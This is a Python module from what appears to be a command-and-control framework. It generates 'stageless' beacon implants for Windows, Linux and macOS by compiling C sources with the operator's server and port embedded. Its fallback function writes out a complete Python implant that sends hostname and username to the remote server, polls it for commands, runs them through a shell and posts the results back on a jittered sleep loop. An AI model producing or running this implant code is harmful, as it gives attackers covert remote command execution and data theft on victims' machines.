"""
Stageless Generator — Generate full implant payloads
"""

import os
import base64
import json
import struct
import subprocess
from typing import Dict, List, Optional, Any, Tuple
from dataclasses import dataclass, field

import sys
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from .stager import StagerConfig
from core.server import CONFIG


@dataclass
class StagelessConfig(StagerConfig):
    """Stageless configuration"""
    implant_type: str = "exe"  # exe, dll, raw
    platform: str = "windows"
    architecture: str = "x64"
    output_name: str = "beacon"
    use_syscalls: bool = True
    use_reflective: bool = False
    minify: bool = True


class StagelessGenerator:
    """
    Generate full stageless implants
    
    Supports:
    - Windows EXE and DLL
    - Linux binary
    - macOS binary
    - Raw shellcode
    - Reflective DLL
    """
    
    def __init__(self, config: Optional[StagelessConfig] = None):
        self.config = config or StagelessConfig()
        self._ensure_output_dir()
    
    def _ensure_output_dir(self):
        os.makedirs(self.config.output_dir, exist_ok=True)
    
    def generate(self, config: Optional[StagelessConfig] = None) -> Tuple[str, bytes]:
        """
        Generate a stageless implant
        
        Args:
            config: Override configuration
            
        Returns:
            (filename, content) tuple
        """
        if config:
            self.config = config
        
        if self.config.platform == "windows":
            return self._generate_windows()
        elif self.config.platform == "linux":
            return self._generate_linux()
        elif self.config.platform == "macos":
            return self._generate_macos()
        else:
            raise ValueError(f"Unsupported platform: {self.config.platform}")
    
    def _generate_windows(self) -> Tuple[str, bytes]:
        """Generate Windows implant"""
        output_ext = ".exe" if self.config.implant_type == "exe" else ".dll"
        filename = f"{self.config.output_name}{output_ext}"
        filepath = os.path.join(self.config.output_dir, filename)
        
        # Build command
        defines = [
            f"-D\"SERVER={self.config.server}\"",
            f"-D\"PORT={self.config.port}\"",
        ]
        
        if self.config.use_syscalls:
            defines.append("-DSYSCALL_MODE")
        if self.config.use_reflective:
            defines.append("-DREFLECTIVE_MODE")
        if self.config.minify:
            defines.append("-DMINIMAL_MODE")
        
        source_dir = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "implant", "windows")
        
        if self.config.implant_type == "exe":
            flags = ["-O2", "-s", "-static", "-mwindows"]
            output_type = "exe"
        else:
            flags = ["-O2", "-s", "-shared"]
            output_type = "dll"
        
        # Check if compiler exists
        compiler = "x86_64-w64-mingw32-gcc"
        if not self._check_compiler(compiler):
            # Fallback to Python-generated payload
            return self._generate_python_stageless()
        
        cmd = [
            compiler,
            os.path.join(source_dir, "beacon.c"),
            "-o", filepath,
            *flags,
            *defines,
            "-I", source_dir,
            "-lwininet", "-lws2_32", "-ladvapi32", "-lcrypt32"
        ]
        
        try:
            result = subprocess.run(cmd, capture_output=True, text=True, check=False)
            if result.returncode == 0 and os.path.exists(filepath):
                with open(filepath, 'rb') as f:
                    content = f.read()
                return filename, content
        except Exception:
            pass
        
        # Fallback
        return self._generate_python_stageless()
    
    def _generate_linux(self) -> Tuple[str, bytes]:
        """Generate Linux implant"""
        filename = f"{self.config.output_name}"
        filepath = os.path.join(self.config.output_dir, filename)
        
        defines = [
            f"-D\"SERVER={self.config.server}\"",
            f"-D\"PORT={self.config.port}\"",
        ]
        
        if self.config.minify:
            defines.append("-DMINIMAL_MODE")
        
        source_dir = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "implant", "linux")
        
        compiler = "gcc"
        if not self._check_compiler(compiler):
            return self._generate_python_stageless()
        
        cmd = [
            compiler,
            "-O2", "-s",
            os.path.join(source_dir, "beacon.c"),
            "-o", filepath,
            *defines,
            "-I", source_dir,
            "-lcurl", "-lssl", "-lcrypto", "-ljansson", "-lpthread", "-ldl"
        ]
        
        try:
            result = subprocess.run(cmd, capture_output=True, text=True, check=False)
            if result.returncode == 0 and os.path.exists(filepath):
                with open(filepath, 'rb') as f:
                    content = f.read()
                return filename, content
        except Exception:
            pass
        
        return self._generate_python_stageless()
    
    def _generate_macos(self) -> Tuple[str, bytes]:
        """Generate macOS implant"""
        filename = f"{self.config.output_name}"
        filepath = os.path.join(self.config.output_dir, filename)
        
        defines = [
            f"-D\"SERVER={self.config.server}\"",
            f"-D\"PORT={self.config.port}\"",
        ]
        
        source_dir = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "implant", "macos")
        
        compiler = "clang"
        if not self._check_compiler(compiler):
            return self._generate_python_stageless()
        
        cmd = [
            compiler,
            "-O2", "-s",
            os.path.join(source_dir, "beacon.c"),
            "-o", filepath,
            *defines,
            "-I", source_dir,
            "-lcurl", "-lssl", "-lcrypto", "-ljansson", "-lpthread", "-ldl",
            "-framework", "CoreFoundation", "-framework", "ApplicationServices"
        ]
        
        try:
            result = subprocess.run(cmd, capture_output=True, text=True, check=False)
            if result.returncode == 0 and os.path.exists(filepath):
                with open(filepath, 'rb') as f:
                    content = f.read()
                return filename, content
        except Exception:
            pass
        
        return self._generate_python_stageless()
    
    def _generate_python_stageless(self) -> Tuple[str, bytes]:
        """Generate Python-based stageless fallback"""
        code = f'''
import requests
import ctypes
import time
import json
import base64
import subprocess
import threading

SERVER = "{self.config.server}"
PORT = {self.config.port}
PATH = "/beacon/"
IMPLANT_ID = None

def generate_id():
    import random
    import string
    return ''.join(random.choices('abcdef0123456789', k=16))

def get_sysinfo():
    import socket
    import os
    hostname = socket.gethostname()
    username = os.getenv('USER') or os.getenv('USERNAME') or 'unknown'
    return {{
        "id": IMPLANT_ID,
        "hostname": hostname,
        "username": username,
        "ip": "0.0.0.0",
        "platform": "windows",
        "arch": "x64",
        "pid": 0
    }}

def communicate(data=None):
    try:
        url = f"http://{{SERVER}}:{{PORT}}{{PATH}}{{IMPLANT_ID}}"
        if data:
            r = requests.post(url, data=base64.b64encode(data.encode()))
        else:
            r = requests.get(url)
        if r.status_code == 200:
            return base64.b64decode(r.content)
    except:
        pass
    return None

def execute_command(cmd):
    try:
        result = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT, timeout=30)
        return result.decode()
    except:
        return "Command failed"

def main():
    global IMPLANT_ID
    IMPLANT_ID = generate_id()
    
    # Register
    register_data = json.dumps({{"register": get_sysinfo()}})
    communicate(register_data)
    
    while True:
        try:
            response = communicate()
            if response:
                data = json.loads(response.decode())
                tasks = data.get("tasks", [])
                for task in tasks:
                    task_id = task.get("task_id")
                    cmd = task.get("command")
                    if cmd:
                        result = execute_command(cmd)
                        result_data = json.dumps({{"task_id": task_id, "result": base64.b64encode(result.encode()).decode()}})
                        communicate(result_data)
                
                sleep = data.get("sleep", 60)
                jitter = data.get("jitter", 30)
                import random
                sleep_ms = (sleep * 1000) + random.randint(-(sleep * jitter * 10), (sleep * jitter * 10))
                time.sleep(max(1, sleep_ms / 1000))
            else:
                time.sleep(60)
        except:
            time.sleep(60)

if __name__ == "__main__":
    main()
'''
        filename = f"{self.config.output_name}_python.py"
        return filename, code.encode()
    
    def _check_compiler(self, compiler: str) -> bool:
        """Check if compiler exists"""
        try:
            subprocess.run([compiler, "--version"], capture_output=True, check=False)
            return True
        except:
            return False
